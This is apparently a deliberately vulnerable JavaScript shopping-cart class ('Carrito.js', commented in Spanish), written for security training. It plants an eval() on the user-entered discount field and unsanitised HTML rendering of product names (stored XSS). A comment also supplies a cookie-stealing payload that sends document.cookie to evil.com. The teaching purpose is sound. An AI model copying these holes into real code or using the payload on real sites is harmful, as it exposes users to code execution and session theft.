// ============================================================
// Carrito.js - Clase para manejo del carrito de compras
// ⚠️ VULNERABILIDADES:
//   - XSS: nombre del producto insertado en HTML sin sanitizar
//   - eval() en el campo de descuento → ejecución de código arbitrario
// ============================================================

var Carrito = (function() {

  function Carrito(logger) {
    this.logger = logger;
    this.items  = [];
  }

  Carrito.prototype.agregar = function(nombre, precio, cantidad) {
    this.items.push({ nombre: nombre, precio: precio, cantidad: cantidad });
    this.logger.info("Producto agregado: " + nombre + " x" + cantidad + " @ $" + precio);
    this.render();
  };

  Carrito.prototype.eliminar = function(index) {
    this.items.splice(index, 1);
    this.logger.info("Item eliminado del carrito");
    this.render();
  };

  Carrito.prototype.limpiar = function() {
    this.items = [];
    this.logger.warn("Carrito limpiado");
    this.render();
  };

  Carrito.prototype.getTotal = function() {
    var total = 0;
    for (var i = 0; i < this.items.length; i++) {
      total += this.items[i].precio * this.items[i].cantidad;
    }
    return total;
  };

  // ⚠️ VULNERABILIDAD CRÍTICA: eval() ejecuta cualquier JS del campo de descuento
  // Prueba en el input: alert(document.cookie)  o  fetch('http://evil.com?c='+document.cookie)
  Carrito.prototype.aplicarDescuento = function(expresion) {
    try {
      var porcentaje  = eval(expresion); // ← ⚠️ eval con input del usuario
      var totalActual = this.getTotal();
      var nuevoTotal  = totalActual - (totalActual * porcentaje / 100);
      this.logger.warn("Descuento aplicado: " + porcentaje + "% → Nuevo total: $" + nuevoTotal.toFixed(2));
      return nuevoTotal;
    } catch (e) {
      this.logger.error("Error al aplicar descuento: " + e.message);
      return this.getTotal();
    }
  };

  // ⚠️ VULNERABILIDAD: innerHTML con carrito[i].nombre sin sanitizar → XSS almacenado
  Carrito.prototype.render = function() {
    var self = this;

    if (this.items.length === 0) {
      $("#tabla-carrito").html('<tr><td colspan="5" style="text-align:center;color:#999;">Carrito vacío</td></tr>');
      $("#total").text("0.00");
      return;
    }

    var html  = "";
    var total = 0;

    for (var i = 0; i < this.items.length; i++) {
      var subtotal = this.items[i].precio * this.items[i].cantidad;
      total += subtotal;

      // ⚠️ XSS: this.items[i].nombre viene del input del usuario sin filtrar
      html += "<tr>" +
        "<td>" + this.items[i].nombre + "</td>" +
        "<td>$" + this.items[i].precio.toFixed(2) + "</td>" +
        "<td>" + this.items[i].cantidad + "</td>" +
        "<td>$" + subtotal.toFixed(2) + "</td>" +
        "<td><button class='btn-danger-custom' onclick='App.carrito.eliminar(" + i + ")'>X</button></td>" +
      "</tr>";
    }

    $("#tabla-carrito").html(html);
    $("#total").text(total.toFixed(2));
  };

  return Carrito;
})();
